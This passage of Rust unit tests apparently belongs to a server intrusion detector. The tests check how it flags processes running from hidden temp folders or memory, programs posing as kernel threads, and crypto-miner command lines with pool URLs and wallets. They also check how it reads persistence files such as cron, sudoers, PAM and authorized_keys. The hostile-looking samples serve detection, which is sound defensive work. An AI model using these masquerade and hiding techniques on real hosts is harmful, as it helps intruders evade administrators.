            ("/tmp/x", 0, "", 2 * HOUR, Some(Warn)),
            ("/tmp/x", 0, "", 2 * DAY, Some(Fail)),
            ("/tmp/x", 0, WEB, 2 * HOUR, Some(Fail)),
            // people do that
            ("/tmp/x", 1000, "", 2 * HOUR, None),
            ("/tmp/x", 1000, "", 2 * DAY, Some(Warn)),
            ("/tmp/.x/y", 1000, "", 10, Some(Info)),
            ("/tmp/.x/y", 1000, "", 2 * HOUR, Some(Warn)),
            ("/dev/shm/x", 1000, "", 90 * DAY, Some(Warn)),
            // hidden where only root can write
            ("/usr/bin/.x/sshd", 0, "", HOUR, Some(Warn)),
            ("/etc/.x", 33, "", HOUR, Some(Warn)),
        ];
        for (exe, uid, cgroup, age, wanted) in cases {
            let p = Process { cgroup: cgroup.to_string(), ..program(exe, *uid, *age) };
            assert_eq!(judge(&p).map(|v| v.level), *wanted, "{exe} of {uid} after {age} s");
        }
        assert_eq!(verdict(&program("/memfd:x", 0, HOUR)), Some((Fail, "runs-from-memory:x".into())));
        assert_eq!(verdict(&program("/usr/bin/.x/sshd", 0, HOUR)), Some((Warn, "runs-hidden:sshd".into())));
        // its file is gone too: it does not want to be found
        let gone = Process { deleted: true, gone: true, ..program("/tmp/x", 33, 20 * MINUTE) };
        assert_eq!(judge(&gone).unwrap().text, "runs from /tmp, and its file was deleted");
        assert_eq!(judge(&gone).unwrap().level, Fail);
    }

    #[test]
    fn test_normal_programs_are_quiet() {
        let container = |exe: &str, age| Process { cgroup: WEB.into(), ..program(exe, 0, age) };
        let deleted = |p: Process, gone| Process { deleted: true, gone, ..p };
        let quiet = [
            program("/usr/sbin/sshd", 0, 90 * DAY),
            // updated, not restarted
            deleted(program("/usr/bin/dockerd", 0, 90 * DAY), false),
            deleted(container("/usr/local/bin/node", 90 * DAY), false),
            // somebody builds
            deleted(program("/home/lena/app/target/debug/deps/app-1f2e", 1000, HOUR), true),
            program("/tmp/go-build123/b001/exe/main", 1000, 5 * DAY),
            program("/tmp/cargo-installAbC/release/build/x/build-script-build", 0, MINUTE),
            Process { builds: true, ..program("/tmp/test-server", 110, 2 * HOUR) },
            // unpacked, or the container runtime
            program("/tmp/.mount_nvimAb/usr/bin/nvim", 1000, 9 * DAY),
            program("/memfd:runc_cloned:/proc/self/exe", 0, 3),
            container("/dev/init", 90 * DAY),
            // the account of a container has `/` as its home folder
            container("/.bun/bin/bun", 90 * DAY),
            // LXC and virtual machines have people of their own
            Process { cgroup: "0::/lxc.payload.dev/x".into(), ..program("/tmp/x", 0, 5 * HOUR) },
            Process { kernel: true, exe: String::new(), name: "kworker/0:1".into(), ..program("", 0, 9 * DAY) },
            Process { name: "dpkg".into(), ..program("/usr/bin/dpkg", 0, MINUTE) },
        ];
        for p in quiet {
            assert_eq!(judge(&p), None, "{:?}", p);
        }
        // worth a word, no more
        let (level, key) = verdict(&program("/tmp/.mount_abc/usr/bin/app", 0, 9 * DAY)).unwrap();
        assert_eq!((level, key.as_str()), (Level::Info, ":app"));
        assert_eq!(verdict(&deleted(program("/opt/app/server", 0, 9 * DAY), true)).unwrap().0, Level::Info);
        assert_eq!(verdict(&deleted(container("/opt/app/server", 9 * DAY), true)).unwrap().0, Level::Info);
        // but no update deletes a program there
        assert_eq!(verdict(&deleted(container("/var/www/html/x", DAY), true)), Some((Level::Warn, "runs-deleted:x".into())));
        assert_eq!(verdict(&deleted(program("/etc/x", 0, DAY), true)), Some((Level::Warn, "runs-deleted:x".into())));
    }

    #[test]
    fn test_programs_that_pretend() {
        let named = |exe: &str, name: &str, args: &[&str]| Process {
            name: name.into(),
            args: args.iter().map(|a| a.to_string()).collect(),
            ..program(exe, 33, MINUTE)
        };
        let fake = named("/usr/bin/perl", "perl", &["[kworker/0:1]"]);
        assert_eq!(verdict(&fake), Some((Level::Fail, "poses-as-kernel:perl".into())));
        assert_eq!(judge(&fake).unwrap().text, "calls itself kworker/0:1, like a part of the kernel, but it is a program");
        assert_eq!(verdict(&named("/opt/a", "kdevtmpfsi", &["a"])), Some((Level::Fail, "poses-as-kernel:a".into())));
        for harmless in [
            &["[", "-f", "/x", "]"][..],
            &["ksmtuned"],
            &["[celery worker]"],
            &["postgres: checkpointer"],
            &["[celeryd: a@b:MainProcess] -active-"],
            &["[]"],
            &["loop.py"],
            &["mdadm"],
        ] {
            assert_eq!(judge(&named("/usr/bin/x", harmless[0], harmless)), None, "{harmless:?}");
        }
        // a name in brackets without a blank: that is how `ps` shows a part of the kernel, whether it has one of that name or not
        for (name, level) in [
            ("[kcached]", Level::Fail),
            ("[watchdogd]", Level::Fail),
            ("[card0-crtc8]", Level::Fail),
            ("[mm_percpu_wq]", Level::Fail),
            ("[netns]", Level::Fail),
            ("[kworker/u8:2-events]", Level::Fail),
            ("[update]", Level::Warn),
        ] {
            assert_eq!(verdict(&named("/usr/bin/x", "x", &[name])), Some((level, "poses-as-kernel:x".into())), "{name}");
        }
        assert_eq!(judge(&named("/usr/bin/x", "x", &["[kcached] "])).unwrap().level, Level::Fail);
        assert_eq!(verdict(&named("/opt/a", "a", &["a", "--url=stratum+tcp://pool.example:3333"])).unwrap().1, "miner:a");
        assert_eq!(verdict(&named("/opt/a", "a", &["a", "-o", "stratum+ssl://pool.example:3333"])).unwrap().1, "miner:a");
        assert_eq!(verdict(&named("/home/lena/xmrig", "xmrig", &["./xmrig"])).unwrap().0, Level::Fail);
        // the short way to name a pool, with something that only a miner needs
        let wallet = "4".repeat(95);
        for args in [
            &["a", "-o", "pool.example:3333", "-u", wallet.as_str(), "-p", "x"][..],
            &["a", "--url=pool.example:443", "--tls", "--user", "lena"],
            &["a", "--url", "pool.example:443", "--algo=rx/0"],
            &["a", "-o", "stratum://pool.example:3333"],
        ] {
            assert_eq!(verdict(&named("/opt/a", "a", args)).map(|v| v.1), Some("miner:a".into()), "{args:?}");
        }
        for args in [
            &["curl", "-o", "x:80", "-u", "lena:pw", "https://example.com"][..],
            &["ssh", "-o", "ProxyJump=a.example:22", "b"],
            &["a", "--url=http://pool.example:443/x", "--tls", "--user", "lena"],
            &["a", "--url", "db.example:5432", "--user", "lena"],
        ] {
            assert_eq!(judge(&named("/usr/bin/a", "a", args)), None, "{args:?}");
        }
        // where root may not see the file, the name says enough
        let unseen = |name: &str, args: &[&str]| Process { unseen: true, ..named("", name, args) };
        assert_eq!(verdict(&unseen("x", &["[kworker/0:1]"])), Some((Level::Fail, "poses-as-kernel:x".into())));
        assert_eq!(verdict(&unseen("xmrig", &["./xmrig"])), Some((Level::Fail, "miner:xmrig".into())));
        assert_eq!(judge(&unseen("nginx", &["nginx: worker process"])), None);
        // somebody looks for one
        assert_eq!(judge(&named("/usr/bin/grep", "grep", &["grep", "stratum+tcp://", "/var/log/syslog"])), None);
        assert_eq!(judge(&named("/usr/bin/bash", "bash", &["bash", "-c", "ps aux | grep stratum+tcp://"])), None);
    }

    /// Everybody can start a program with the name of one that is accepted.
    #[test]
    fn test_a_finding_is_about_one_program() {
        let ids = |list: &[(&str, u32)]| {
            let mut s = healthy();
            s.processes = list.iter().map(|(exe, uid)| program(exe, *uid, 2 * HOUR)).collect();
            let mut f = Vec::new();
            review_programs(&s, &mut f);
            f.iter().map(|x| x.key.clone()).collect::<Vec<_>>()
        };
        let one = ids(&[("/var/tmp/agent", 33)]);
        assert_eq!(without_mark(&one[0]), "runs-from-tmp:agent");
        // the same program twice is one finding; of another account, or in another folder, it is another one
        assert_eq!(ids(&[("/var/tmp/agent", 33), ("/var/tmp/agent", 33)]), one);
        for other in [("/var/tmp/agent", 0), ("/var/tmp/x/agent", 33), ("/tmp/agent", 33)] {
            let both = ids(&[("/var/tmp/agent", 33), other]);
            assert!(both.len() == 2 && both.contains(&one[0]) && both[0] != both[1], "{both:?}");
        }
        // a folder with a new name at each start is no news
        assert_eq!(ids(&[("/tmp/tmp.a8Xk2LmQ0z/run", 33)]), ids(&[("/tmp/tmp.Zz81kkQp3x/run", 33)]));
        for (path, open) in [
            ("/tmp/tmp.a8Xk2LmQ0z/run", "/tmp/tmp.*/run"),
            ("/tmp/tmpab12cd/x.AbCdEf", "/tmp/*/x.AbCdEf"),
            ("/tmp/systemd-private-0a1b2c3d4e-nginx.service-QwErTy/tmp/x", "/tmp/systemd-private-*-nginx.service-*/tmp/x"),
            ("/var/tmp/x86_64/lib-1.2.3/agent", "/var/tmp/x86_64/lib-1.2.3/agent"),
            ("/tmp/agent", "/tmp/agent"),
            ("/tmp/a//.b_/c", "/tmp/a//.b_/c"),
            ("/opt/tmp.a8Xk2LmQ0z/run", "/opt/tmp.a8Xk2LmQ0z/run"),
        ] {
            assert_eq!(without_random(path), open);
        }
    }

    #[test]
    fn test_scripts_in_temp_folders() {
        let script = |uid, age, args: &[&str]| Process {
            args: args.iter().map(|a| a.to_string()).collect(),
            ..program(&format!("/usr/bin/{}", args[0]), uid, age)
        };
        assert_eq!(verdict(&script(33, HOUR, &["bash", "/tmp/.x/run.sh"])), Some((Level::Fail, "runs-from-tmp:run.sh".into())));
        assert_eq!(verdict(&script(33, HOUR, &["python3", "-u", "/dev/shm/a.py"])).unwrap().0, Level::Fail);
        assert_eq!(verdict(&script(33, HOUR, &["perl", "/tmp/a.pl"])), Some((Level::Warn, "runs-from-tmp:a.pl".into())));
        assert_eq!(verdict(&script(1000, 3 * HOUR, &["bash", "/tmp/.x/run.sh"])).unwrap().0, Level::Warn);
        // started with a name only: it is in the folder where the program works
        let within = |folder: &str, in_place, args: &[&str]| Process { folder: folder.into(), in_place, ..script(33, 3 * HOUR, args) };
        assert_eq!(verdict(&within("/dev/shm", true, &["python3", "bot.py"])), Some((Level::Fail, "runs-from-tmp:bot.py".into())));
        assert_eq!(verdict(&within("/tmp/.x", true, &["bash", "./run.sh"])).unwrap().0, Level::Fail);
        assert_eq!(verdict(&within("/tmp/.x/y", true, &["bash", "../run.sh"])).unwrap().0, Level::Fail);
        // a service that went to /tmp after its start, and one whose folder is not known
        assert_eq!(judge(&within("/tmp", false, &["python3", "app.py"])), None);
        assert_eq!(judge(&within("/tmp/work", false, &["python3", "app.py"])), None);
        assert_eq!(judge(&within("", true, &["python3", "app.py"])), None);
        assert_eq!(judge(&within("/opt/app", true, &["python3", "app.py"])), None);
        // no service goes to a hidden folder there: the script was deleted, or its folder
        let hidden = judge(&within("/tmp/.x", false, &["perl", "bot.pl"])).unwrap();
        assert_eq!((hidden.level, hidden.name.as_str(), hidden.path.as_str()), (Level::Fail, "bot.pl", "/tmp/.x/bot.pl"));
        assert_eq!(hidden.text, "works in a hidden folder in /tmp, and the script it was started with is not there");
        let gone = Process { folder_gone: true, ..within("/tmp/x", false, &["perl", "bot.pl"]) };
        assert_eq!(verdict(&gone), Some((Level::Warn, "runs-from-tmp:bot.pl".into())));
        assert_eq!(judge(&within("/dev/shm/x", false, &["perl", "bot.pl"])).unwrap().level, Level::Fail);
        // with the full path it is certain
        let text = |in_place| judge(&Process { in_place, ..script(33, HOUR, &["bash", "/tmp/.x/run.sh"]) }).unwrap().text;
        assert_eq!(text(true), "is a script that runs from a hidden folder in /tmp");
        assert_eq!(text(false), "is a script that runs from a hidden folder in /tmp, and its file was deleted");
        // the first word is what somebody likes it to be: `exec -a sshd bash /tmp/.x/run.sh`
        let disguised = Process { exe: "/usr/bin/bash".into(), ..script(33, HOUR, &["sshd", "/tmp/.x/run.sh"]) };
        assert_eq!(verdict(&disguised), Some((Level::Fail, "runs-from-tmp:run.sh".into())));
        // where root may not see the file, the first word is all there is
        let unseen = Process { exe: String::new(), unseen: true, ..script(33, HOUR, &["perl", "/tmp/.x/run.pl"]) };
        assert_eq!(verdict(&unseen).unwrap().0, Level::Fail);
        let quiet = [
            script(33, MINUTE, &["bash", "/tmp/install.sh"]),
            script(0, 90 * DAY, &["bash", "/tmp/metadata-scripts1234/startup-script"]),
            script(1000, 9 * DAY, &["bash", "/tmp/a.sh"]),
            script(1000, 9 * DAY, &["bash", "--rcfile", "/tmp/.x/rc", "-i"]),
            script(0, 9 * DAY, &["bash", "/opt/a.sh", "/tmp/.x/data"]),
            script(0, 9 * DAY, &["python3", "-m", "http.server", "/tmp/.x"]),
            script(0, 9 * DAY, &["bash", "-c", "sleep 9 /tmp/.x/y"]),
        ];
        for p in quiet {
            assert_eq!(judge(&p), None, "{:?}", p.args);
        }
    }

    // --- files ---

    #[test]
    fn test_areas() {
        let more = ["/usr/local/etc/sudoers.d".to_string()];
        let cases = [
            ("/etc/ld.so.preload", Some(Area::Preload)),
            ("/etc/sudoers.d/lena", Some(Area::Sudo)),
            ("/etc/sudoers-rs", Some(Area::Sudo)),
            ("/etc/ssh/sshd_config", Some(Area::Sshd)),
            ("/etc/ssh/sshd_config.d/10-x.conf", Some(Area::Sshd)),
            ("/etc/systemd/system.control/x.service.d/y.conf", Some(Area::Unit)),
            ("/usr/lib/systemd/system-generators/x", None),
            ("/usr/local/etc/sudoers.d/x", Some(Area::Sudo)),
            ("/var/spool/cron/crontabs/lena", Some(Area::Cron)),
            ("/etc/cron.hourly/gcc.sh", Some(Area::Cron)),
            ("/etc/init.d/x", Some(Area::Boot)),
            ("/etc/rc.local", Some(Area::Boot)),
            ("/etc/pam.d/sshd", Some(Area::Pam)),
            ("/etc/systemd/system/ssh.service.d/x.conf", Some(Area::Unit)),
            ("/home/lena/.config/systemd/user/x.service", Some(Area::Unit)),
            ("/etc/profile.d/x.sh", Some(Area::Login)),
            ("/home/lena/.bashrc", Some(Area::Home)),
            ("/home/lena/.bash_aliases", Some(Area::Home)),
            ("/home/lena/.config/fish/config.fish", Some(Area::Home)),
            ("/home/lena/.ssh/rc", Some(Area::Home)),
            ("/etc/default/ssh", Some(Area::Settings)),
            ("/home/lena/rc", None),
            ("/etc/passwd", None),
        ];
        for (path, area) in cases {
            assert_eq!(Area::of(path, &more), area, "{path}");
        }
        // names that sudo, cron, PAM and systemd skip
        for (path, used) in [
            ("/etc/sudoers.d/README", true),
            ("/etc/sudoers.d/lena.bak", false),
            ("/etc/cron.d/x", true),
            ("/etc/cron.d/x.dpkg-dist", false),
            ("/etc/cron.hourly/gcc.sh", false),
            ("/etc/pam.d/sshd.ucf-dist", false),
            ("/etc/systemd/system/x.service", true),
            ("/etc/systemd/system/x.service~", false),
            ("/etc/init.d/README", false),
            ("/etc/default/ssh", true),
            ("/etc/default/ssh.dpkg-old", false),
            ("/var/spool/cron/crontabs/a.b", true),
        ] {
            assert_eq!(is_used(path, Area::of(path, &[]).unwrap()), used, "{path}");
        }
    }

    #[test]
    fn test_what_is_read_of_whom() {
        let nobody = |_: &str| false;
        let passwd = sys::parse_passwd(PASSWD);
        let (system, own) = patterns(&passwd, &key_files(DEFAULT_KEY_FILES, &passwd), &nobody);
        for wanted in [
            PRELOAD,
            SSHD_CONFIG,
            "/etc/cron.d/*",
            "/etc/init.d/*",
            "/root/.bashrc",
            "/root/.config/systemd/user/*",
            "/root/.ssh/authorized_keys",
            "/var/spool/cron/crontabs/root",
        ] {
            assert!(system.iter().any(|p| p == wanted), "{wanted}");
        }
        // what an account can write is read apart from the rest
        assert!(!system.iter().any(|p| p.starts_with("/home") || p.starts_with(AT_JOBS) || p.ends_with("crontabs/lena")));
        assert_eq!(own.iter().map(|o| o.account.as_str()).collect::<Vec<_>>(), [AT, "lena", "postgres", "www-data"]);
        for wanted in ["/home/lena/.bashrc", "/home/lena/.config/systemd/user/*/*", "/var/spool/cron/crontabs/lena"] {
            assert!(own[1].scripts.iter().any(|p| p == wanted), "{wanted}");
        }
        assert_eq!(own[1].keys, ["/home/lena/.ssh/authorized_keys", "/home/lena/.ssh/authorized_keys2"]);
        // no login shell, no login scripts; and a home folder is a name, not a pattern
        assert_eq!(own[3].scripts, ["/var/spool/cron/crontabs/www-data"]);
        let odd = patterns(&sys::parse_passwd("x:x:1001:1::/home/*:/bin/sh\n"), &BTreeMap::new(), &nobody).1;
        assert!(odd[1].scripts.iter().any(|p| *p == format!("{}/.bashrc", exactly("/home/*"))));
        // somebody who shares root's home folder has no say in what is root's
        let two = sys::parse_passwd("toor:x:1000:0::/root:/bin/sh\nroot:x:0:0::/root:/bin/bash\n");
        let (system, own) = patterns(&two, &key_files(DEFAULT_KEY_FILES, &two), &nobody);
        assert!(system.iter().any(|p| p == "/root/.bashrc") && own[1].scripts.len() == 1 && own[1].keys.is_empty());
        // nobody can log in with it, but its services start with the server
        let own = patterns(&passwd, &BTreeMap::new(), &|name| name == "www-data").1;
        assert!(own[3].scripts.iter().any(|p| p == "/var/www/.config/systemd/user/*"), "{:?}", own[3]);
        assert!(!own[3].scripts.iter().any(|p| p.ends_with(".bashrc")), "{:?}", own[3]);

        let s = healthy();
        for (path, account) in [
            ("/var/spool/cron/crontabs/lena", Some("lena")),
            ("/var/spool/cron/crontabs/root", None),
            ("/var/spool/cron/atjobs/a0001", Some(AT)),
            ("/home/lena/.config/systemd/user/x.service", Some("lena")),
            ("/home/lenas/.bashrc", None),
            ("/var/www/x", Some("www-data")),
            ("/root/.bashrc", None),
            ("/etc/cron.d/x", None),
        ] {
            assert_eq!(s.account_of(path), account, "{path}");
        }
    }

    /// Accounts of a directory: those that have files on this server.
    #[test]
    fn test_accounts_that_are_not_in_passwd() {
        let dir = std::env::temp_dir().join(format!("sq-intrusion-homes-{}", std::process::id()));
        std::fs::create_dir_all(dir.join("lena")).unwrap();
        std::fs::create_dir_all(dir.join("example.com/kim")).unwrap();
        let top = dir.display().to_string();
        let person = |name: &str, home: &str| PasswdEntry {
            name: name.into(),
            uid: 50_000,
            gid: 50_000,
            home: home.into(),
            shell: "/bin/bash".into(),
        };
        let all = || {
            vec![
                person("lena", &format!("{top}/lena/")),
                person("kim", &format!("{top}/example.com/kim")),
                person("never-here", &format!("{top}/never-here")),
                person("no-such-folder", &format!("{top}/other.com/no")),
                // it has a crontab
                person("jobs", "/nonexistent/jobs"),
                person("nowhere", "/"),
            ]
        };
        let named = BTreeSet::from(["jobs".to_string()]);
        let names = |list: &[PasswdEntry]| list.iter().map(|p| p.name.clone()).collect::<Vec<_>>();
        let (here, fetched) = with_files_here(all(), &named, &[]);
        assert_eq!((names(&here), fetched.len()), (vec!["lena".into(), "kim".into(), "jobs".into()], 0));
        // an automounter would bring the folder of everybody who is asked for
        let mount = |point: &str, kind: &str, options: &str| {
            parse_mounts(&format!("36 25 0:31 / {point} rw,relatime shared:13 - {kind} x rw,fd=41,pgrp=1,{options},pipe_ino=7\n")).remove(0)
        };
        let auto = [mount(&top, "autofs", "indirect"), mount(&format!("{top}/lena"), "nfs4", "rw")];
        let (here, fetched) = with_files_here(all(), &named, &auto);
        assert_eq!((names(&here), fetched), (vec!["jobs".into()], BTreeSet::from([top.clone()])));
        let auto = [mount(&format!("{top}/lena"), "autofs", "direct")];
        let (here, fetched) = with_files_here(all(), &named, &auto);
        assert_eq!((names(&here), fetched), (vec!["kim".into(), "jobs".into()], BTreeSet::from([format!("{top}/lena")])));
        // systemd brings the whole folder at once, and something inside a home folder is not the home folder
        let auto = [mount(&top, "autofs", "direct"), mount(&top, "nfs4", "rw"), mount(&format!("{top}/lena/nas"), "autofs", "direct")];
        let (here, fetched) = with_files_here(all(), &named, &auto);
        assert_eq!((names(&here), fetched.len()), (vec!["lena".into(), "kim".into(), "jobs".into()], 0));
        assert_eq!(named_there(&format!("{top}/%u")), BTreeSet::from(["lena".to_string(), "example.com".to_string()]));
        assert_eq!(named_there("/etc/ssh/%h/%u").len() + named_there(".ssh/authorized_keys").len() + named_there("x/%u").len(), 0);
        let _ = std::fs::remove_dir_all(&dir);

        // their keys and jobs are looked at like those of all others
        let mut s = healthy();
        s.directory = vec![person("kim", "/home/example.com/kim")];
        s.key_files = key_files(DEFAULT_KEY_FILES, &s.people().cloned().collect::<Vec<_>>());
        let mut s = recorded(s);
        s.files.push(file("/home/example.com/kim/.ssh/authorized_keys", DEPLOY));
        s.files.push(file("/home/example.com/kim/.config/systemd/user/x.service", "[Service]\nExecStart=/dev/shm/x\n"));
        let all = messages(&review(&s));
        for start in ["warn new-key:kim:", "fail dangerous-job:/home/example.com/kim/.config/systemd/user/x.service "] {
            assert!(all.iter().any(|m| m.starts_with(start)), "{start}\n{all:?}");
        }
        // who comes and goes in the directory is no news
        assert!(!all.iter().any(|m| m.contains("new account")), "{all:?}");
        assert_eq!(s.user(Some(50_000)), "kim");
        let shown = plain(&render_show(&s));
        assert!(shown.contains("kim with an SSH key; the account is one of a directory service"), "{shown}");
        s.fetched = BTreeSet::from(["/home".to_string()]);
        let last = review(&s).pop().unwrap();
        assert_eq!((last.level, last.unchecked), (Level::Info, true));
        assert_eq!(
            last.message,
            "not looked at: home folders that an automounter brings from another server when somebody logs in (/home)"
        );
    }

    #[test]
    fn test_files_of_accounts_are_read_apart() {
        let own = |name: &str| Own {
            account: name.into(),
            scripts: vec![format!("/home/{name}/.bashrc")],
            keys: vec![format!("/home/{name}/.ssh/authorized_keys")],
        };
        let all = [own("lena"), own("kim"), own("git")];
        // one that is too slow, or has too much
        let read = |slow: &'static str| {
            move |patterns: &[String], _: Limits| Collected {
                complete: !patterns.iter().any(|p| p.contains(slow)),
                files: patterns.iter().filter(|p| !p.contains(slow)).map(|p| file(p, "x")).collect(),
                ..Collected::default()
            }
        };
        let (found, unread) = collect_own(&all, &read("of nobody"));
        assert_eq!((found.files.len(), found.complete, unread.len()), (6, true, 0));
        let (found, unread) = collect_own(&all, &read("kim/.bashrc"));
        assert_eq!((found.files.len(), found.complete, unread), (5, true, BTreeSet::from(["kim".to_string()])));

        // the scripts their jobs start
        let script = |path: &str| Script { path: path.into(), text: "x".into() };
        let read = |slow: &'static str| {
            move |paths: &[String], _: usize| {
                (paths.iter().filter(|p| !p.contains(slow)).map(|p| script(p)).collect(), !paths.iter().any(|p| p.contains(slow)))
            }
        };
        let jobs = |list: &[(&str, usize)]| -> BTreeMap<String, Starts> {
            let of = |name: &str, n: usize| (0..n).map(|i| (format!("/home/{name}/a.service"), format!("/home/{name}/{i}.sh"))).collect();
            list.iter().map(|(name, n)| (name.to_string(), of(name, *n))).collect()
        };
        let (found, unread) = read_started_by(jobs(&[("kim", 2), ("lena", 3)]), &read("of nobody"));
        assert_eq!((found.len(), unread.len()), (5, 0));
        let (found, unread) = read_started_by(jobs(&[("kim", 2), ("lena", 3)]), &read("kim/1"));
        assert_eq!((found.len(), unread), (4, BTreeSet::from(["kim".to_string()])));
        // many long ones: what one account has takes nothing from another
        let long = |paths: &[String], most: usize| {
            let fits = paths.len().min(most / SCRIPT_AT_MOST);
            let text = "x".repeat(SCRIPT_AT_MOST);
            (paths[..fits].iter().map(|p| Script { path: p.clone(), text: text.clone() }).collect(), fits == paths.len())
        };
        let (found, unread) = read_started_by(jobs(&[("kim", 100), ("lena", 3)]), &long);
        assert_eq!((found.len(), unread), (11, BTreeSet::from(["kim".to_string()])));
        // a script that both of them name is read for the one with little, and once
        let mut both = jobs(&[("kim", 100), ("lena", 3)]);
        both.get_mut("lena").unwrap().extend([0, 99].map(|i| ("/home/lena/.bashrc".to_string(), format!("/home/kim/{i}.sh"))));
        let (found, unread) = read_started_by(both, &long);
        assert_eq!((found.len(), unread), (12, BTreeSet::from(["kim".to_string()])));
        let of: Vec<&str> = found.iter().filter(|(_, script, _)| script.starts_with("/home/kim/")).map(|(job, ..)| job.as_str()).collect();
        assert_eq!((of.len(), of.last()), (9, Some(&"/home/lena/.bashrc")));
        let mut both = jobs(&[("kim", 2), ("lena", 1)]);
        both.get_mut("lena").unwrap().push(("/home/lena/.bashrc".to_string(), "/home/kim/1.sh".to_string()));
        assert_eq!(read_started_by(both, &long).0.len(), 3);
        let names: Vec<String> = (0..50).map(|n| format!("user{n:02}")).collect();
        let (found, unread) = read_started_by(jobs(&names.iter().map(|n| (n.as_str(), 100)).collect::<Vec<_>>()), &long);
        assert_eq!((found.len(), unread.len()), (64, 50), "32 MB of all of them");
    }

    /// What jobs name is limited for each account: nobody takes the time, or the memory, from the others.
    #[test]
    fn test_scripts_of_jobs() {
        let mut s = healthy();
        let of = |files: &[File]| {
            let account = |path: &str| s.account_of(path).map(String::from);
            scripts_of_jobs(files, &s.passwd, &account)
        };
        let paths = |list: &Starts| list.iter().map(|(_, script)| script.clone()).collect::<Vec<_>>();
        let cron = file("/etc/cron.d/x", "0 3 * * * root /srv/a.sh; sh /srv/b >> /var/x/b.log\n");
        let crontab = |jobs: usize| {
            let lines = (0..jobs).map(|n| format!("*/5 * * * * cd /srv/site{n} && php wp-cron.php > cron.log 2>&1; sh /srv/b\n"));
            file("/var/spool/cron/crontabs/lena", &lines.collect::<String>())
        };
        let found = of(&[crontab(300), cron.clone()]);
        assert_eq!((paths(&found.of_system), found.whole), (vec!["/srv/a.sh".to_string(), "/srv/b".to_string()], true));
        assert_eq!((found.of_accounts["lena"].len(), found.too_many.len()), (300, 0), "each site once, and /srv/b is known");
        assert_eq!(found.of_shell, BTreeSet::from(["/srv/b".to_string()]));
        // named by another account too: that one's list says so as well
        let other = file("/var/spool/cron/crontabs/www-data", "0 3 * * * php /srv/site1/wp-cron.php; /srv/a.sh\n");
        let found = of(&[crontab(300), other.clone(), cron.clone()]);
        assert_eq!(paths(&found.of_accounts["www-data"]), ["/srv/site1/wp-cron.php"]);
        let found = of(&[crontab(600), other, cron.clone()]);
        assert_eq!((found.of_accounts["www-data"].len(), found.too_many), (1, BTreeSet::from(["lena".to_string()])));
        // too many, too long: only of this account
        for (path, text) in [
            ("/var/spool/cron/crontabs/lena", crontab(600).content),
            ("/home/lena/.bashrc", "cd aaaaaa;./x\n".repeat(20_000)),
            ("/home/lena/.bashrc", format!("a={}\n", "/x".repeat(2_000)) + &"b=$a/c\n./x\n".repeat(20_000)),
        ] {
            let begun = std::time::Instant::now();
            let found = of(&[file(path, &text), cron.clone()]);
            assert_eq!((found.of_system.len(), found.whole, &found.too_many), (2, true, &BTreeSet::from(["lena".to_string()])), "{path}");
            let size: usize = paths(&found.of_accounts["lena"]).iter().map(String::len).sum();
            assert!(size <= 1 << 20 && begun.elapsed().as_secs() < 5, "{size} bytes in {:?}", begun.elapsed());
        }
        let many = (0..1_200).map(|n| format!("0 3 * * * root /srv/{n}.sh\n")).collect::<String>();
        let found = of(&[file("/etc/cron.d/y", &many)]);
        assert_eq!((found.of_system.len(), found.whole), (1_000, false));

        // commands inside of commands inside of commands: sq reads so much of them, and says where it stopped
        let nested = |levels: usize| {
            let marks = ["!", "%", "^", "+", ",", "-", ".", "/", ":", "=", "?", "@", "~", "*", "&", ";", "|", "$"];
            let level = |inner: String, n: usize| {
                let text = marks[3 * n..3 * n + 3].iter().fold(inner, |text, mark| format!("qx{mark}\n{text}\n{mark}"));
                format!("perl <<A{n}\n{text}\nA{n}\n")
            };
            (0..levels).fold("a ".repeat(1_000), level)
        };
        for (path, text, open) in
            [("/home/lena/.bashrc", nested(5), true), ("/home/lena/.bashrc", nested(1), false), ("/srv/b", nested(5), true)]
        {
            let begun = std::time::Instant::now();
            s = healthy();
            match path {
                "/srv/b" => {
                    s.files.push(cron.clone());
                    s.scripts.push((cron.path.clone(), path.into(), text));
                }
                _ => s.files.push(file(path, &text)),
            }
            let mut f = Vec::new();
            review_jobs(&s, &mut f);
            let said = messages(&f).iter().any(|m| m.starts_with(&format!("warn suspicious-job:{path} {path} {TOO_DEEP}")));
            assert!(said == open && begun.elapsed().as_secs() < 5, "{path}: {:?} in {:?}", messages(&f), begun.elapsed());
        }
    }

    #[test]
    fn test_parse_collected() {
        let out = "stat\t26\t2026-12-20 10:15\t/etc/cron.d/x\nstat\t7\t2026-12-21 08:00\t/etc/systemd/system/a.service\nlong\t/etc/cron.d/huge\n\
            stat\t9\t2026-12-21 08:00\t/etc/cron.d/y\nodd\t/etc/cron.d/a?b\n\
            link\t/etc/systemd/system/a.service\t../../../opt/a b/a.service\nmd5\t0cc1\x20\x20/etc/cron.d/x\n\
            /etc/cron.d/x\n # first\n * * * * * root stat\t1\n/etc/systemd/system/a.service\n [Unit]\n@@end\n";
        let c = parse_collected(out);
        assert!(c.complete);
        assert_eq!((c.too_long, c.odd_names), (vec!["/etc/cron.d/huge".to_string()], vec!["/etc/cron.d/a?b".to_string()]));
        assert_eq!(c.unread, ["/etc/cron.d/y"], "it is there and not empty, and nothing came");
        assert_eq!(c.files.len(), 2);
        assert_eq!((c.files[0].date.as_str(), c.files[0].md5.as_str()), ("2026-12-20 10:15", "0cc1"));
        assert_eq!(c.files[0].content, "# first\n* * * * * root stat\t1\n");
        assert_eq!(c.files[1].link.as_deref(), Some("/opt/a b/a.service"));
        // cut in the middle: half a file is none
        let c = parse_collected("stat\t0\t2026-12-20 10:15\t/a\nstat\t5\t2026-12-20 10:15\t/b\n/b\n one\n tw");
        assert_eq!((c.complete, c.files.len(), c.unread), (false, 1, vec!["/b".to_string()]));
        // `find` was not allowed to look; and names that are no text can look the same
        let c = parse_collected("denied\t/home/m\\303\\274ller/.bashrc\ndenied\t/home/it\\'s/a\\nb\\\\\n@@end\n");
        assert_eq!(c.unread, ["/home/müller/.bashrc", "/home/it's/a?b\\"]);
        let c = parse_collected("stat\t0\t2026-12-20 10:15\t/etc/cron.d/\u{fffd}\nstat\t0\t2026-12-20 10:15\t/etc/cron.d/x\n@@end\n");
        assert_eq!((c.odd_names, c.files.len()), (vec!["/etc/cron.d/\u{fffd}".to_string()], 1));
        let sum = |line| checksum_line(line).unwrap();
        assert_eq!(sum("0cc1  /etc/a  b"), ("0cc1".to_string(), "/etc/a  b".to_string()));
        assert_eq!(sum("\\0cc1  /etc/a\\\\x2db"), ("0cc1".to_string(), "/etc/a\\x2db".to_string()));
        assert_eq!(resolve("/etc/systemd/system/x.wants/a.service", "../a.service"), "/etc/systemd/system/a.service");
